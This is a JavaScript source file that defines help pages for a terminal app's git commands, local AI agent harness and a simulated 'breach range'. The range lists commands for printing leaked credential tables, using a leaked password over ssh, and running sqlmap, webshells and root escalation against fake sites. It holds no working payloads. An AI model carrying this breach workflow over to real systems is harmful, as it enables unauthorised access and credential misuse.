  /* Every command this shell answers to that bash does not: its git commands (which work on the Repositories store)
     and the mcode harness's slash commands. They are handed to the help index, so the help window lists the whole
     shell instead of bash's commands alone. The help window's playground is only a copy of the app's files, so these
     pages offer Copy to my terminal instead of a Run button. */
  function moundshellCommands() {
    const activeName = shellDisplayName();
    const git = (name, syntax, description, options, examples, aliases) => ({
      name, chapter: 'Git in the moundshell', syntax, description, options: options || [],
      examples: examples || [], aliases: aliases || [], runnable: false,
      added: 'Git here is this app’s own repository store (MoundHub), not a .git folder on disk: in App-only mode it reads and writes the Repositories tab. In Whole-PC mode, real `git` runs on your PC.'
    });
    const harness = (name, syntax, description, options, examples, aliases, native) => ({
      name, chapter: 'mcode harness', syntax, description: Array.isArray(description) ? description : [description], options: options || [],
      examples: examples || [], aliases: aliases || [], runnable: false,
      added: native ? '' : 'This belongs to the mcode harness built into the moundshell, not to ' + activeName + ': it is read by the harness before the shell sees the line.'
    });
    const own = (name, syntax, description, options, examples, aliases, chapter) => ({
      name, chapter: chapter || 'Browser & the breach range', syntax,
      description: Array.isArray(description) ? description : [description], options: options || [],
      examples: examples || [], aliases: aliases || [], runnable: false,
      added: 'Built into MoundShell (works across Bash, Zsh, PowerShell, and Command Prompt — in both App-only and Whole-PC modes).'
    });
    const lang = (name, syntax, description, options, examples, aliases) => ({
      name, chapter: 'Languages in the moundshell', syntax,
      description: Array.isArray(description) ? description : [description], options: options || [],
      examples: examples || [], aliases: aliases || [], runnable: false,
      added: 'In App-only mode these run inside sealed in-page sandboxes against ~/app files; in Whole-PC mode your PC’s own installed runtimes answer.'
    });
    return [
      /* ---- MoundShell Controls, Shell Switcher & Scope Mode ---- */
      own('shell switcher', 'Toolbar dropdown: Bash / PowerShell / CMD / Zsh / POSIX sh / WSL', [
        'Switch MoundShell between every OS shell type at any time using the Shell dropdown in the top bar. Your current folder, files, history, git state, and mcode session carry over cleanly when you switch.',
        'Every shell’s native syntax, flags, aliases, pipelines, and Help manual activate immediately when chosen.'
      ], [
        ['🐧 Bash / Linux', 'POSIX/Linux shell with pipes, redirections, loops, functions, and Unix tools (prompt ends with $)'],
        ['🪟 PowerShell', 'Object-pipeline Windows shell with cmdlets (Get-ChildItem, Where-Object, Sort-Object, Select-Object, aliases like gci/gc/sls)'],
        ['⌨️ Command Prompt', 'Classic Windows CMD shell with /switches (dir /s /b, findstr /i /n, tasklist, icacls, certutil, %VAR% expansion)'],
        ['🍎 Zsh / macOS', 'macOS Zsh shell (% prompt) with Zsh builtins (setopt, print, whence, pushd/popd) and macOS tools (brew, sw_vers, pbcopy/pbpaste, mdfind, mdls, sysctl, diskutil, launchctl, shasum, md5)'],
        ['🐚 POSIX sh', 'Portable Bourne/POSIX shell syntax'],
        ['🌐 MoundShell (all shells)', 'Every command from every shell at once — bash, POSIX sh, Zsh/macOS, Command Prompt and PowerShell — on one terminal and one set of files'],
        ['⚡ pwsh / WSL', 'Automatically added when PowerShell 7 or WSL is installed on your PC']
      ], [['help', 'open the Help window for whichever shell is active']], ['shells', 'dropdown'], 'MoundShell modes & shortcuts'),
      own('moundshell all shells', 'Shell dropdown → 🌐 MoundShell (all shells)', [
        'One terminal that answers to every shell at the same time. `ls`, `cat`, `grep`, `sed` and `awk` are there, so are `dir`, `type`, `copy`, `del`, `tasklist`, `ipconfig` and `certutil` from Command Prompt, every PowerShell cmdlet (`Get-ChildItem`, `Get-Process`, `Select-String`, `ConvertTo-Json`), and the macOS tools (`sw_vers`, `brew`, `pbcopy`, `mdfind`, `mdls`, `diskutil`). Type `help` and the window lists every command from every shell, with the shells that know each one.',
        'It works in all three modes: App only (this app’s files), Whole PC (your real computer — the line runs in the first of PowerShell, Command Prompt or Bash that understands it), and the Sandbox (Drama PC and Murder Mystery, where every command, photo, vault, flag and accusation works).',
        'Where two shells use the same word differently, the line you type decides: `type notes.txt` reads the file while `type ls` describes the command, `find "patch" notes.txt` searches text while `find . -name "*.txt"` walks the tree, and `sort /r` and `tree /f` use their Command Prompt switches.'
      ], [
        ['🌐 MoundShell (all shells)', 'the combined shell — every command in one place'],
        ['ls / dir / Get-ChildItem', 'the same folder, listed three ways'],
        ['type notes.txt / find . -name "*.txt"', 'same word, the path you give picks the shell’s meaning']
      ], [['help', 'the combined manual: every command from every shell']], ['all shells', 'combined shell', 'moundshell mode'], 'MoundShell modes & shortcuts'),
      own('app only vs whole pc', 'Toolbar toggle: 📦 App only  ⇄  🖥 Whole PC', [
        'Toggle whether MoundShell operates strictly on the Moundshroud app source tree (App only) or directly on your real computer (Whole PC).',
        'In App-only mode, commands see only ~/app (or C:\\app in PowerShell/CMD) and edits are backed up automatically. In Whole-PC mode, commands run with the permissions of your Windows account. Type tools to see tool paths, pcdiag help for Windows diagnostics, or interactive to open a terminal for programs that need keyboard input.'
      ], [
        ['📦 App only', 'Safe sandbox mounted on Moundshroud’s source files only; nothing outside the app can be touched'],
        ['🖥 Whole PC', 'Runs real commands on your computer in the selected shell; preserves cwd and variables across turns'],
        ['Ctrl+C', 'Cancels a long-running Whole-PC command (or stops mcode)'],
        ['Ctrl+L', 'Clears the terminal screen (same as clear / cls / Clear-Host)'],
        ['Ctrl+T', 'Opens or hides the MoundShell drawer from anywhere in Moundshroud'],
        ['↑ / ↓', 'Cycles through your command history'],
        ['Shift+Enter', 'Inserts a newline for multiline scripts without running yet'],
        ['Esc', 'Closes the Help window or minimizes the shell']
      ], [['clear', 'clear the terminal output'], ['cls', 'Windows alias to clear the terminal output'], ['Clear-Host', 'PowerShell cmdlet to clear the screen']], ['scope', 'whole pc', 'shortcuts', 'keys'], 'MoundShell modes & shortcuts'),

      /* ---- Git in MoundShell ---- */
      git('git', 'git <subcommand>', [
        'git in the moundshell writes to the repository store behind MoundHub (https://moundhub.com, in the Browser), not to a hidden .git folder. A commit made here is waiting there, and git push records the push.',
        'In Whole-PC mode, your PC’s real git executable runs against real repositories instead.'
      ], [
        ['init [name]', 'make a repository for this app'],
        ['status', 'what changed since the newest commit'],
        ['add -A | <path>', 'stage your changes'],
        ['commit -m "message"', 'save a commit on MoundHub'],
        ['push', 'push the newest commit (to origin on MoundHub)'],
        ['log --oneline', 'the commit history'],
        ['branch | remote -v | diff | show', 'the branch, the remote, pending diffs, and the newest commit'],
        ['restore --staged | reset --staged', 'unstage files']
      ], [['git help', 'the short list of git commands in this shell'], ['git status', 'check staged, modified, and untracked files']], ['git help', 'git --help']),
      git('git init', 'git init [name]', ['Makes a new repository for this app and records it on MoundHub. Starts on branch main with no commits yet.'], [['[name]', 'optional repository name']], [['git init my-project', 'create a repository called my-project']], ['init']),
      git('git status', 'git status', ['Shows what has changed since the newest commit: files you staged, files that changed, and files this shell created.'], [], [['git status', 'staged, changed and new files']], ['status']),
      git('git add', 'git add -A | git add <path>', ['Stages changes so the next commit records them. git add -A stages everything this shell changed; git add web/js/core.js stages one file.'], [['-A', 'stage every change this shell made'], ['--all', 'the same as -A'], ['<path>', 'stage one file or folder']], [['git add -A', 'stage everything this shell changed'], ['git add web/js/core.js', 'stage one file']], ['add']),
      git('git commit', 'git commit -m "message"', ['Saves the staged changes as a commit on MoundHub. -m sets the message; -a stages tracked changes first.'], [['-m "message"', 'the commit message'], ['-a', 'stage tracked changes first'], ['--allow-empty', 'permitted when nothing changed']], [['git commit -m "first commit"', 'save a first commit'], ['git commit -am "fix the header"', 'stage and commit in one step']], ['commit']),
      git('git push', 'git push [origin]', ['Pushes the newest commit strictly to MoundHub (https://moundhub.com) in the app’s browser. External git hosts are blocked in App-only mode.'], [['origin', 'the MoundHub remote (https://moundhub.com/moundshroud/<repo>.git)']], [['git push', 'push the newest commit to MoundHub']], ['push']),
      git('git log', 'git log [--oneline]', ['Lists commits, newest first. --oneline prints one compact line per commit.'], [['--oneline', 'one line per commit']], [['git log --oneline', 'compact history']], ['log']),
      git('git branch', 'git branch', ['Prints the branch this repository is on.'], [], [['git branch', 'the current branch']], ['branch']),
      git('git remote', 'git remote [-v] | git remote add origin <moundhub-url>', ['Shows the MoundHub remotes, or sets origin to a https://moundhub.com repository URL.'], [['-v', 'show the MoundHub URL'], ['add origin <url>', 'point origin at a MoundHub repository']], [['git remote -v', 'the MoundHub remote and its URL'], ['git remote add origin https://moundhub.com/moundshroud/app.git', 'point origin at MoundHub']], ['remote']),
      git('git diff', 'git diff', ['Shows a unified diff of what changed since the newest commit (or of the staged files when something is staged).'], [], [['git diff', 'the pending change as a diff']], ['diff']),
      git('git show', 'git show', ['Prints the newest commit: its id, author, message and the files it changed.'], [], [['git show', 'the newest commit']], ['show']),
      git('git restore', 'git restore --staged [path]', ['Unstages files, with or without naming them.'], [['--staged', 'unstage the named files (or everything)']], [['git restore --staged web/js/core.js', 'unstage one file']], ['restore']),
      git('git reset', 'git reset [--staged] [path]', ['With --staged it unstages files.'], [['--staged', 'unstage files']], [['git reset --staged', 'unstage everything']], ['reset']),

      /* ---- mcode harness ---- */
      harness('/help', '/help', 'Lists every mcode harness command, with what each one does.', [], [['/help', 'the harness command list']], ['?']),
      harness('/chat', '/chat <question>', 'Talks to the local model, and it may look before it answers: it searches the app’s own files (read-only) and can run read-only commands here (ls, cat, grep, find, git status, nmap, status, hint …). It never writes, builds, installs or deletes anything — /code is for work that changes something.', [['<question>', 'any question about the app, shell commands, or active breach range']], [['/chat where is the terminal help built?', 'a question about this app or shell']]),
      harness('/code', '/code [task]', 'The agent in this shell. Point it at a file to fix or a target to work and it plans, runs one command at a time against this shell’s files or the breach range, and inspects each command’s real output.', [['[task]', 'coding, debugging, or breach task for mcode to carry out']], [['/code add a keyboard shortcut for the shell', 'a task mcode carries out here'], ['/code work the breach range and list the vulnerabilities you find', 'a simulated engagement on an offline page']]),
      harness('/swarm', '/swarm [run|add|set|roles|help]', 'Runs several local agents at once, one per role, each with its own model. /swarm help explains every subcommand.', [['run <task>', 'start the multi-agent swarm on a task'], ['add <role>', 'add a worker role'], ['set <role> <model>', 'assign a local model to a role'], ['roles', 'list configured swarm roles'], ['help', 'full swarm usage']], [['/swarm', 'open the swarm'], ['/swarm roles', 'list worker roles']]),
      harness('/model', '/model [name|number]', 'Lists installed local AI models or selects the one mcode uses.', [['[name|number]', 'pick a model by name or list number']], [['/model', 'list and choose a model']], ['/models']),
      harness('/tool', '/tool', 'Creates, lists, or tests reusable text tools that /code can invoke.', [], [['/tool', 'open the tool maker']]),
      harness('/rule', '/rule', 'Saves persistent reply and coding rules for /chat and /code.', [], [['/rule', 'open the reply rules']]),
      harness('/autonomy', '/autonomy careful|normal|auto', 'Controls how often mcode pauses before executing commands.', [['careful', 'ask confirmation before every command'], ['normal', 'pause between multi-step actions'], ['auto', 'run without pausing']], [['/autonomy careful', 'ask before each command'], ['/autonomy auto', 'run autonomously']], ['/strict', '/trust']),
      harness('/think', '/think on|off', 'Shows or hides mcode’s short reasoning summary before each step.', [['on', 'show reasoning summaries'], ['off', 'hide reasoning summaries']], [['/think off', 'hide the step summaries']], ['/thoughts']),
      harness('/whip', '/whip [on|off]', 'OpenWhip: turns the pointer into a whip you can crack over the reply to nudge mcode. Ctrl+C puts it away.', [['on', 'enable OpenWhip'], ['off', 'disable OpenWhip']], [['/whip on', 'take out the whip']]),
      harness('/find', '/find <text>', 'Searches this shell’s recent transcript output.', [['<text>', 'word or phrase to locate in scrollback']], [['/find terminal', 'find a word in the recent output']]),
      harness('/scan', '/scan', 'Lists the local AI models this PC’s hardware can run.', [], [['/scan', 'what this PC can run']]),
      harness('/theme', '/theme [name]', 'Sets the prompt color theme.', [['aurora|ember|ocean|forest|candy|mono|matrix|plain', 'built-in palette name']], [['/theme ocean', 'switch the prompt colour']]),
      harness('/color', '/color accent #rrggbb', 'Sets one prompt colour as a hex value.', [['accent #rrggbb', 'hex colour code']], [['/color accent #7fd1ff', 'set the accent colour']], ['/colour']),
      harness('/stats', '/stats', 'Shows replies, /code runs, steps, commands, and answers in this session.', [], [['/stats', 'this session so far']], ['/usage', '/about']),
      harness('/new', '/new', 'Starts a fresh mcode conversation and stops anything running.', [], [['/new', 'start again']]),
      harness('/stop', '/stop', 'Stops the running AI turn. Ctrl+C does the same.', [], [['/stop', 'stop the turn']]),
      harness('/submit', '/submit', 'Submits mcode’s last verified puzzle answer.', [], [['/submit', 'submit the last answer']]),
      harness('/plan', '/plan', 'Prints mcode’s current objective and starting plan.', [], [['/plan', 'what mcode is working on']]),
      harness('/dir', '/dir', 'Shows where mcode is currently working (~/app in App-only mode or PC cwd in Whole-PC mode).', [], [['/dir', 'where it works']]),
      harness('/reach', '/reach', 'Reports what mcode can reach in the current scope mode.', [], [['/reach', 'what it can reach']]),
      harness('/net', '/net', 'Explains the offline network rules for mcode.', [], [['/net', 'the network rules']], ['/web']),
      harness('/exit', '/exit', 'Leaves the mcode harness and returns to the active shell prompt.', [], [['/exit', 'back to the shell'], ['/bye', 'the same thing']], ['/quit', '/bye']),
      harness('mcode', 'mcode [question]', 'Opens the mcode harness or passes a question straight to /code.', [['[question]', 'optional immediate prompt']], [['mcode where is the help built?', 'ask the harness']]),
      harness('logout', 'logout', 'Closes the moundshell (or exits an active breach/remote session first), the same as exit.', [], [['logout', 'close the shell']], ['exit'], true),

      /* ---- Languages in MoundShell ---- */
      lang('langs', 'langs', 'Lists every programming language and database engine MoundShell runs directly from the prompt (Python 3, Node.js, SQLite3, Scheme, Prolog, Forth, BASIC, Brainfuck).', [], [['langs', 'list every supported language and example']], ['languages']),
      lang('python3', 'python3 [script.py | -c "code"]', 'Runs Python 3 scripts, one-liners (-c), or an interactive >>> REPL. In App-only mode it runs inside a sealed in-page interpreter over ~/app; in Whole-PC mode it runs your PC’s real Python.', [['-c "code"', 'run a one-line Python snippet'], ['script.py', 'run a Python file'], ['(no args)', 'start an interactive >>> Python REPL (exit() leaves it)']], [['python3 -c "print(sum(range(10)))"', 'run a Python one-liner'], ['python3', 'open interactive Python REPL']], ['python', 'py']),
      lang('node', 'node [script.js | -e "code"]', 'Runs JavaScript with Node.js. Supports script files, -e one-liners, and pipes/redirections.', [['-e "code"', 'evaluate JavaScript inline'], ['-p "expr"', 'evaluate and print expression'], ['script.js', 'run a JS file']], [['node -e "console.log(6*7)"', 'run JavaScript inline'], ['node server.js', 'inspect or run a script']], ['nodejs']),
      lang('sqlite3', 'sqlite3 [options] [database [SQL]]', 'App-only accepts SQL in the in-page sandbox. Whole-PC runs the native SQLite CLI when it is on PATH or sqlite3.exe has been placed in engines/micro. In Whole-PC use :memory: for temporary queries or open interactive for the SQLite prompt.', [['-readonly', 'open a local database read-only in Whole-PC mode'], ['-csv', 'emit CSV in Whole-PC mode']], [['sqlite3 "SELECT 1+1;"', 'run a query in App-only mode'], ['sqlite3 :memory: "SELECT 1+1;"', 'run a query in Whole-PC mode']], ['sqlite']),

      /* ---- Browser, Tor/VPN & Breach Range ---- */
      own('browser', 'browser [list|tabs|sites [q]|dark|virus]', 'Lists every offline library and every website in the Cyber Desktop browser — MoundHub, Moundshroud Search, the Fake Dark Web, and all generated fake-internet websites.', [
        ['list', 'list offline libraries and key Cyber Desktop sites'],
        ['sites [query]', 'search generated fake-internet websites'],
        ['dark', 'list Fake Dark Web .onion hidden services'],
        ['tabs', 'show tabs currently open in the Browser'],
        ['virus', 'explain how to scan a site for a simulated pop-up trap']
      ], [['browser', 'libraries and Cyber Desktop sites'], ['browser sites bank', 'search generated sites'], ['browser dark', 'the Fake Dark Web: every onion hidden service'], ['browser tabs', 'pages open right now']], ['browser list']),
      own('browser read', 'browser read <n|slug|host|url|current>', 'Reads any imported page or Cyber Desktop browser website (including paths like /.env or /robots.txt).', [
        ['<n|slug|host|url>', 'site number, slug, domain, or full URL'],
        ['current', 'read the website currently open in the Browser']
      ], [['browser read 1', 'read your newest imported library'], ['browser read current', 'read the website currently open']], ['browser cat']),
      own('browser source', 'browser source <n|slug|host|url|current>', 'Prints the raw HTML, JSON, or script source of any imported library or Cyber Desktop website.', [
        ['<n|slug|host|url|current>', 'target site or current open tab']
      ], [['browser source 1', 'the HTML as stored'], ['browser source current', 'raw HTML of the open tab']], ['browser src']),
      own('browser open', 'browser open <n|slug|host|url|current>', 'Opens any library or Cyber Desktop website in the Browser (minting new domains on demand just like the address bar).', [
        ['<n|slug|host|url|current>', 'target site to open in the Browser tab']
      ], [['browser open 1', 'show it in the Browser'], ['browser open moundhub.com', 'open MoundHub']], ['browser go']),
      own('difficulty', 'difficulty [site|current|dark|gov|all]', 'Rates how hard a fake-internet site is to breach, explaining each real security factor on that site.', [
        ['<host|name|url>', 'rate one specific site'],
        ['current', 'rate the page open in the Browser'],
        ['dark', 'rank every .onion site hardest first'],
        ['gov', 'rank the nine government and police portals'],
        ['all', 'rank every fake-internet site hardest first']
      ], [['difficulty cai-intel.onion', 'how hard the CAI portal is, and why'], ['difficulty', 'rate the page open in the Browser'], ['difficulty gov', 'the nine government and police portals']]),
      own('tor', 'tor [on|off|circuit|newid|status|sites [q]|gov|wiki|more|check <host>|open <host>]', 'Controls the simulated Tor network for MoundShell and the Cyber Desktop Browser. With Tor on, .onion addresses resolve via curl, iwr, and Browser.', [
        ['on / off', 'turn the Tor circuit on or off'],
        ['status', 'print guard, middle, exit relays and apparent public IP'],
        ['circuit', 'swap the three relays while keeping your session'],
        ['newid', 'build a fresh circuit and drop site cookies/history'],
        ['sites [q]', 'search .onion hidden services'],
        ['gov', 'list government and police .onion portals'],
        ['wiki', 'open The Hidden Wiki directory'],
        ['check <host>', 'test whether an .onion host answers'],
        ['open <host>', 'open an .onion host in the Browser'],
        ['more', 'mint another page of .onion services']
      ], [['tor', 'the three relays and exit address'], ['tor on', 'build a circuit'], ['tor newid', 'fresh circuit and clean identity'], ['tor gov', 'government and police onion portals'], ['tor sites bank', 'search hidden services']], ['onion', 'circuit']),
      own('vpn', 'vpn [on [cc]|off|list|connect <provider|cc>|status]', 'Controls the simulated VPN tunnel for MoundShell and the Browser. Composes with Tor and adds a tun0 interface in `ip a`.', [
        ['on [CC]', 'connect VPN (optionally choosing a 2-letter country code like SE, CH, JP)'],
        ['off', 'disconnect the VPN tunnel'],
        ['list', 'list available simulated VPN providers and countries'],
        ['connect <provider|cc>', 'connect to a named provider or country'],
        ['status', 'show current VPN state and exit address']
      ], [['vpn', 'show tunnel state'], ['vpn on', 'connect default provider'], ['vpn on CH', 'connect through a Swiss exit'], ['vpn list', 'every provider'], ['vpn off', 'disconnect']], ['tunnel']),
      own('virus', 'virus [status|list|scan <site|current>|clean]', 'Cyber Desktop anti-malware from MoundShell: inspect any website for simulated pop-up traps or clean active fake pop-ups off the desktop.', [
        ['status', 'show whether fake pop-ups are currently active'],
        ['scan <site|current>', 'scan a website for simulated trap payloads'],
        ['clean', 'remove active fake pop-ups from the Cyber Desktop'],
        ['list', 'explain why sites are not pre-labelled']
      ], [['virus status', 'desktop infection status'], ['virus scan current', 'scan the open browser website'], ['virus clean', 'remove active fake pop-ups']], ['antivirus', 'av', 'malware']),
      own('pentest', 'pentest [on|off]', 'Switches MoundShell identity between moundshroud@moundshroud and kali@pentest (requires Cyber Desktop VM running).', [
        ['on', 'switch to kali@pentest (Cyber VM must be running)'],
        ['off', 'return to moundshroud@moundshroud'],
        ['(no args)', 'toggle between users']
      ], [['pentest', 'toggle kali@pentest'], ['pentest off', 'return to moundshroud@moundshroud']]),
      own('leaked', 'leaked <host|web|virus|current>', 'Prints the user credential table leaked at /dump/users.csv on any fake-internet site (account, email, role, city, IP, password).', [
        ['<host>', 'domain or site name'],
        ['current', 'the site open in the Browser'],
        ['web', 'pick a random fake-internet site']
      ], [['leaked bank', 'user table of a fake bank'], ['leaked current', 'the site open in the Browser']], ['userdump', 'siteusers']),
      own('ssh', 'ssh [user@]<leaked ip> [password]', 'Opens a simulated session on the PC behind an IP from a leaked user table (or real SSH in Whole-PC mode).', [
        ['[user@]<ip>', 'target host or leaked IP address'],
        ['-p <port>', 'specify SSH port'],
        ['exit', 'leave the remote PC and return to MoundShell']
      ], [['nmap 10.14.200.20', 'find the machine behind a leaked IP'], ['ssh marcus.whitfield@10.14.200.20', 'log in with the leaked password'], ['exit', 'leave the remote PC']], ['remote']),
      own('breach', 'breach [n|slug|host|web [n]|virus [n]|current] | breach end', 'Starts a simulated security engagement against any Cyber Desktop website or offline library with nmap, whatweb, gobuster, curl, sqlmap, webshell, and root escalation.', [
        ['<n|slug|host>', 'target a specific library or website'],
        ['current', 'target the site currently open in the Browser'],
        ['web [n]', 'target a generated fake-internet site'],
        ['end', 'leave the active breach range']
      ], [['breach', 'target your current site or library'], ['breach web 3', 'target a fake-internet site'], ['breach current', 'target the open browser site'], ['breach end', 'leave the range']], ['breach range']),
      own('solve', 'solve [FLAG{...}]', 'Submits a FLAG{...} found on the fake internet, Browser library, or Open Range PC to earn practice bank credit.', [
        ['FLAG{...}', 'flag token to verify and bank'],
        ['(no args)', 'show where flags live and your solved count']
      ], [['solve FLAG{...}', 'bank a flag you found'], ['solve', 'where flags are, and your progress']], ['flag', 'flags', 'submit']),
      own('range', 'range [page]', 'Lists the Moundshroud Open Range — an endless index of simulated PCs at https://range.moundshroud.lab with IPs, OS, open ports, and difficulty.', [
        ['[page]', 'page number to browse (1, 2, 3, …)']
      ], [['range', 'the first page of practice PCs'], ['range 4', 'a later page'], ['breach 10.66.1.2', 'start an engagement on a range PC']]),
      own('paths', 'paths [host|url|web|virus|current]', 'Prints a web-tester path checklist (robots.txt, .env, /login, admin, backups, APIs) formatted as URLs for any Cyber Desktop site.', [
        ['<host|url|current|web>', 'target site to generate probe URLs for']
      ], [['paths', 'the checklist every tester runs'], ['paths current', 'addresses for the open browser website']], ['wordlist', 'pathlist']),
      own('targets', 'targets [query|virus|all]', 'Lists every valid breach/recon target: open Browser site, offline libraries, MoundHub, Search, and generated Cyber Desktop sites with their IPs.', [
        ['[query]', 'filter targets by keyword'],
        ['all', 'show full target catalog']
      ], [['targets', 'what can be targeted right now'], ['targets bank', 'filter websites by keyword']]),
      own('walkthrough', 'guide [list|next|<n>|intro|off]', 'Step-by-step interactive breach walkthrough: scope, recon, path discovery, SQLi, IDOR, path traversal, SSRF, command injection, webshell, privesc, root, and report.', [
        ['list', 'show the entire walkthrough ladder and completion checkmarks'],
        ['next', 'advance to the next step after the current objective is ticked'],
        ['<n>', 'jump to step number N'],
        ['intro', 're-read the engagement introduction'],
        ['off', 'turn off the guided walkthrough']
      ], [['guide', 'turn on and start at step 1'], ['guide next', 'move on once the range ticks the step'], ['guide list', 'see the whole ladder']], ['walk', 'tutorial']),

      /* ---- App Control, Juice Shop & Toolkit ---- */
      own('app', 'app [tabs|open|theme|status|note|ask|search|settings|toast|play|stop]', 'Drives the entire Moundshroud app from MoundShell: switch tabs, change themes, save notes, ask Chat, search libraries, open Settings, or launch games.', [
        ['tabs', 'list every tab id and label'],
        ['open <tab>', 'switch to a tab (home, chat, web, lib, files, notes, cyber, play, settings, …)'],
        ['theme <name>', 'switch the app UI theme'],
        ['status', 'show current tab, theme, and running state'],
        ['note <text>', 'append a note in the Notes tab'],
        ['ask <question>', 'send a prompt to the Chat tab'],
        ['search <query>', 'search offline libraries'],
        ['play <game>', 'open a game in the Games tab'],
        ['stop', 'stop active streaming/tasks']
      ], [['app', 'where the app is, and every tab'], ['app open cyber', 'switch to the Cyber tab'], ['app theme paper', 'change the theme']], ['moundshroud', 'shroud'], 'App control & Toolkit'),
      own('app open', 'app open <tab>', 'Switches Moundshroud to any tab by id, label, or prefix.', [
        ['<tab>', 'home, chat, web, lib, files, notes, study, lang, studio, sky, lab, timeline, tools, cyber, play, settings']
      ], [['app open lib', 'open the Library'], ['app open chat', 'open Chat']], [], 'App control & Toolkit'),
      own('juice', 'juice [status|start|stop|open|pentest|guide [n]]', 'Controls OWASP Juice Shop on this PC from MoundShell: start/stop it, open it in the Browser, run a local pentest check, or follow the built-in walkthrough.', [
        ['status', 'check whether Juice Shop is running'],
        ['start / stop', 'boot or stop Juice Shop locally'],
        ['open', 'open Juice Shop in the Browser'],
        ['pentest', 'run the guided security audit against local Juice Shop'],
        ['guide [n]', 'read the Juice Shop vulnerability walkthrough']
      ], [['juice start', 'boot the shop'], ['juice pentest', 'audit it from here'], ['juice guide', 'open the walkthrough'], ['juice open', 'show it in the Browser']], ['juiceshop'], 'App control & Toolkit'),
      own('tools', 'tools [<name> <args…>]', 'In Whole-PC mode, tools lists rg, fd, jq, sd, and sqlite3 with their executable paths when available. Type toolkit for the Cyber Toolkit index. In other scopes, tools opens the Toolkit index.', [
        ['list', 'show the tool index for the current scope'],
        ['dns <domain>', 'DNS record lookup'],
        ['whois <domain>', 'domain registration lookup'],
        ['portscan <host>', 'TCP port check (only systems you own/have permission to test)'],
        ['headers <url>', 'inspect HTTP security headers'],
        ['mynetwork / connections', 'inspect local interfaces and active sockets']
      ], [['tools', 'every tool and its arguments'], ['tools dns example.com', 'run DNS lookup'], ['tools portscan localhost', 'check local ports']], ['tool', 'toolkit'], 'App control & Toolkit'),
      { name: 'interactive', chapter: 'Whole-PC tools', syntax: 'interactive', runnable: false, pcOnly: true,
        description: ['Open a real Windows terminal in the selected shell and current folder. The combined shell opens PowerShell. Use the terminal prompt to run full-screen editors, interactive Git commands, and other installed programs, then select Close to return to MoundShell.'],
        examples: [['interactive', 'open the terminal']] },
      { name: 'pcdiag', chapter: 'Whole-PC tools', syntax: 'pcdiag events [LOG [COUNT]] | hash FILE | signature FILE | copy-preview SOURCE DESTINATION', runnable: false, pcOnly: true,
        description: ['Inspect the Windows PC using its built-in tools. File and folder paths are relative to the current Windows folder. Quote paths with spaces. Events, hashes, and signatures return JSON.'],
        options: [['events', 'recent Windows events (System and 15 by default, up to 100)'], ['hash', 'compute SHA-256'], ['signature', 'show an Authenticode signature and signer'], ['copy-preview', 'list what a folder copy would do without copying files']],
        examples: [['pcdiag events Application 5', 'show five recent Application events'], ['pcdiag hash "my file.txt"', 'hash a file'], ['pcdiag copy-preview "Source Folder" "Backup Folder"', 'preview a copy']] },
      own('secrets', 'secrets [path]', 'Scans a folder or file inside Moundshroud for leaked API keys, tokens, private keys, and high-entropy secrets (values are masked).', [
        ['[path]', 'optional folder or file to scan (default: whole project)']
      ], [['secrets web/js', 'scan the app’s own scripts'], ['secrets', 'scan the whole project']], ['scan-secrets'], 'App control & Toolkit'),
      own('strings', 'strings <file> [min]', 'Extracts printable ASCII text runs (default 4+ chars) from any file, binary, image, or archive.', [
        ['<file>', 'file path to inspect'],
        ['-n <min>', 'minimum run length (default 4)']
      ], [['strings web/moundshroud.ico', 'readable strings inside the icon']], [], 'App control & Toolkit'),
      own('hashdir', 'hashdir [path]', 'Computes a SHA-256 checksum manifest for every file in a folder.', [
        ['[path]', 'folder to hash (default: current folder)']
      ], [['hashdir web/js', 'SHA-256 manifest of the app’s scripts']], ['checksums'], 'App control & Toolkit'),
      own('rg', 'rg <pattern> [dir]', 'Fast ripgrep text search across files.', [
        ['<pattern>', 'text or regex pattern to match'],
        ['[dir]', 'optional folder to restrict search']
      ], [['rg terminal web/js', 'every line that mentions terminal']], ['ripgrep'], 'App control & Toolkit'),
      own('fd', 'fd [pattern] [dir]', 'Fast file finder matching filenames across directories.', [
        ['[pattern]', 'filename pattern'],
        ['[dir]', 'starting folder']
      ], [['fd cyber web/js', 'files with cyber in the name']], [], 'App control & Toolkit'),
      own('jq', 'jq [-r] [-c] <filter> [file]', 'JSON processor: pretty-prints, filters fields (.a.b, .[0], .[], keys, length, select(...)), works on files or piped JSON.', [
        ['-r', 'raw output without quotes around strings'],
        ['-c', 'compact single-line JSON output'],
        ['<filter>', 'jq filter such as ., .name, .items[].id, keys, length']
      ], [['jq .name web/phone-manifest.json', 'extract one field'], ['echo \'{"a":1}\' | jq .a', 'filter piped JSON']], [], 'App control & Toolkit'),
      own('sd', 'sd <find> <replace> <file>', 'Fast text replacement. App-only previews changes. Whole-PC runs native sd, which edits named files in place by default. Pipe text into sd to write the result to stdout.', [
        ['<find>', 'pattern to find'],
        ['<replace>', 'replacement text'],
        ['<file>', 'target file']
      ], [['sd colour color web/js/themes.js', 'preview a replacement in App-only mode'], ['Get-Content web/js/themes.js | sd colour color', 'preview a replacement in Whole-PC PowerShell']], [], 'App control & Toolkit')
    ];
  }

  /* The combined shell's manual: the pages of every shell this terminal can host, merged into one list. A command that
     two shells share is listed once, with every shell that knows it under it, so the window really shows every command
     available across all shells. Built once and kept — the manuals do not change while the app is running. */
  let combinedPages = null;
  function combinedCommandPages() {
    if (combinedPages) return combinedPages;
    const TP = window.TerminalPlayground;
    const shells = TP && Array.isArray(TP.shells) ? TP.shells : [];
    const wanted = id => ['bash', 'sh', 'zsh', 'cmd', 'powershell', 'pwsh'].includes(String(id || '').toLowerCase());
    const byKey = new Map(), order = [];
    for (const sh of shells) {
      if (sh.range || !wanted(sh.id)) continue;
      let idx = null;
      try { idx = TP.manual && TP.manual.buildIndex ? TP.manual.buildIndex(sh) : null; } catch (e) { idx = null; }
      for (const page of (idx && idx.pages) || []) {
        const key = page && page.key;
        if (!key) continue;
        const hit = byKey.get(key);
        if (hit) { if (!hit.shells.includes(sh.name)) hit.shells.push(sh.name); continue; }
        const row = {
          key, name: page.name, shells: [sh.name], chapter: page.chapter || 'Commands',
          syntax: page.syntax || page.name, description: page.description || [], options: page.options || [],
          examples: page.examples || [], aliases: page.aliases || [], runnable: page.runnable !== false
        };
        byKey.set(key, row);
        order.push(row);
      }
    }
    combinedPages = order.map(row => ({
      name: row.name,
      chapter: row.chapter,
      syntax: row.syntax,
      description: [].concat(row.description || []).concat(['Available in: ' + row.shells.join(', ') + '.']),
      options: row.options,
      examples: row.examples,
      aliases: row.aliases,
      runnable: row.runnable,
      added: 'Every shell on one terminal: bash, POSIX sh, Zsh/macOS, Command Prompt and PowerShell, all against the same files.'
